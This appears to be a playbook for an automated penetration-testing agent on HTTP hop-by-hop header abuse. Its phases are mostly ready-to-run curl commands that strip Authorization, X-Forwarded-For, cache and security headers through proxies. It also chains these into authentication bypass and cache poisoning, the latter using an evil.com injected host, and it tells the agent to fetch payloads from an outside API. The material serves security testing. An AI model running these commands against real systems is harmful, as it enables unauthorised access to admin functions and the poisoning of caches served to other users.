# Hop-by-Hop Header Abuse

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=header-injection&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

HTTP hop-by-hop headers are headers intended only for the immediate connection (between
client and proxy, or proxy and backend) — not forwarded to the next hop. The `Connection`
header declares which headers are hop-by-hop. By injecting header names into the
`Connection` header, an attacker can instruct intermediate proxies to STRIP those headers
before forwarding, potentially removing authentication, cache control, or security headers.

## When to Use

- Application sits behind a reverse proxy (Nginx, HAProxy, Envoy, Cloudflare, AWS ALB)
- Multiple proxy layers between client and backend
- Access control relies on headers (X-Forwarded-For, Authorization, X-Real-IP)
- Cache behavior controlled by headers

## Phase 1 — Detect Proxy Infrastructure

```bash
# Check for proxy indicators
curl -sI "$TARGET" | grep -iE "via:|x-forwarded|x-cache|x-proxy|server:|x-varnish|cf-ray"

# Check if Connection header affects response
curl -sI "$TARGET" -H "Connection: close"
curl -sI "$TARGET" -H "Connection: keep-alive"
```

## Phase 2 — Header Stripping Attacks

### Strip Authorization Header
```bash
# Normal request (authenticated)
curl -s "$TARGET/admin" -H "Authorization: Bearer $TOKEN" -w "\n%{http_code}"

# Request proxy to strip Authorization
curl -s "$TARGET/admin" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Connection: close, Authorization" \
  -w "\n%{http_code}"

# If the backend returns a different response (e.g., default admin access when
# no auth header present), the stripping worked
```

### Strip X-Forwarded-For (IP-based ACL bypass)
```bash
# If backend grants access based on X-Forwarded-For
curl -s "$TARGET/internal" \
  -H "X-Forwarded-For: 127.0.0.1" \
  -H "Connection: close, X-Forwarded-For" \
  -w "\n%{http_code}"

# Strip X-Real-IP
curl -s "$TARGET/internal" \
  -H "Connection: close, X-Real-IP" \
  -w "\n%{http_code}"
```

### Strip Cache-Control Headers
```bash
# Force caching of sensitive responses by stripping no-cache directives
curl -s "$TARGET/api/me" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Connection: close, Cache-Control, Pragma" \
  -w "\n%{http_code}"

# Check if response gets cached
curl -s "$TARGET/api/me" -sI | grep -i "x-cache\|age:\|cf-cache"
```

### Strip Security Headers
```bash
# Try stripping various headers
for header in "X-CSRF-Token" "X-Request-ID" "Cookie" "Host" "X-Api-Key" \
  "X-Forwarded-Proto" "X-Forwarded-Host"; do
  echo "=== Stripping: $header ==="
  curl -s -o /dev/null -w "%{http_code}" "$TARGET/api/endpoint" \
    -H "Connection: close, $header"
done
```

## Phase 3 — Proxy-Specific Behaviors

### Nginx
```bash
# Nginx passes hop-by-hop headers by default unless proxy_set_header overrides
# Test if Nginx strips declared hop-by-hop headers
curl -s "$TARGET" -H "Connection: close, X-Custom-Auth" -H "X-Custom-Auth: admin"
```

### HAProxy
```bash
# HAProxy has option http-restrict-req-hdr-names
# Test header name injection
curl -s "$TARGET" -H "Connection: close, Transfer-Encoding"
```

### Envoy/Istio
```bash
# Envoy strips specific headers but may miss custom ones
curl -s "$TARGET" -H "Connection: close, x-envoy-internal" -H "x-envoy-internal: true"
```

## Phase 4 — Chained Attacks

### Cache Poisoning via Header Stripping
```bash
# Step 1: Send request that strips Vary header
curl -s "$TARGET/page" -H "Connection: close, Vary" -H "X-Forwarded-Host: evil.com"

# Step 2: If response caches without Vary, subsequent users get poisoned content
curl -s "$TARGET/page" | grep "evil.com"
```

### Auth Bypass via Header Stripping
```bash
# If backend defaults to admin when Authorization header is absent
# (misconfigured "trust the proxy" pattern)
curl -s "$TARGET/admin/users" -H "Connection: close, Authorization" -w "\n%{http_code}"
```

## Phase 5 — Validation

```bash
# Step 1: Baseline (normal request)
BASELINE=$(curl -s "$TARGET/api/me" -H "Authorization: Bearer $TOKEN")

# Step 2: With hop-by-hop stripping
STRIPPED=$(curl -s "$TARGET/api/me" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Connection: close, Authorization" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem)

# Step 3: Compare responses
echo "Baseline: $BASELINE"
echo "Stripped: $STRIPPED"
# Different responses = header stripping confirmed
```

## Severity Classification

| Finding | Severity |
|---|---|
| Auth header stripped → unauthenticated admin access | Critical |
| IP restriction bypassed via header stripping | High |
| Cache poisoning via stripped Vary/Cache-Control | High |
| Security header stripping (CSRF token, API key) | Medium–High |
| Header stripping confirmed but no security impact | Low |

## References

- HackTricks: Abusing Hop-by-Hop Headers
- Nathan Davison: Abusing HTTP Hop-by-Hop Request Headers (2019)
- RFC 2616 Section 13.5.1: Hop-by-hop headers

## Handoff

After confirming hop-by-hop abuse:
- Auth bypass → chain with `authentication-flow-bypass`
- Cache poisoning → chain with `web-cache-poisoning`
- Run `triage-validation` on the finding
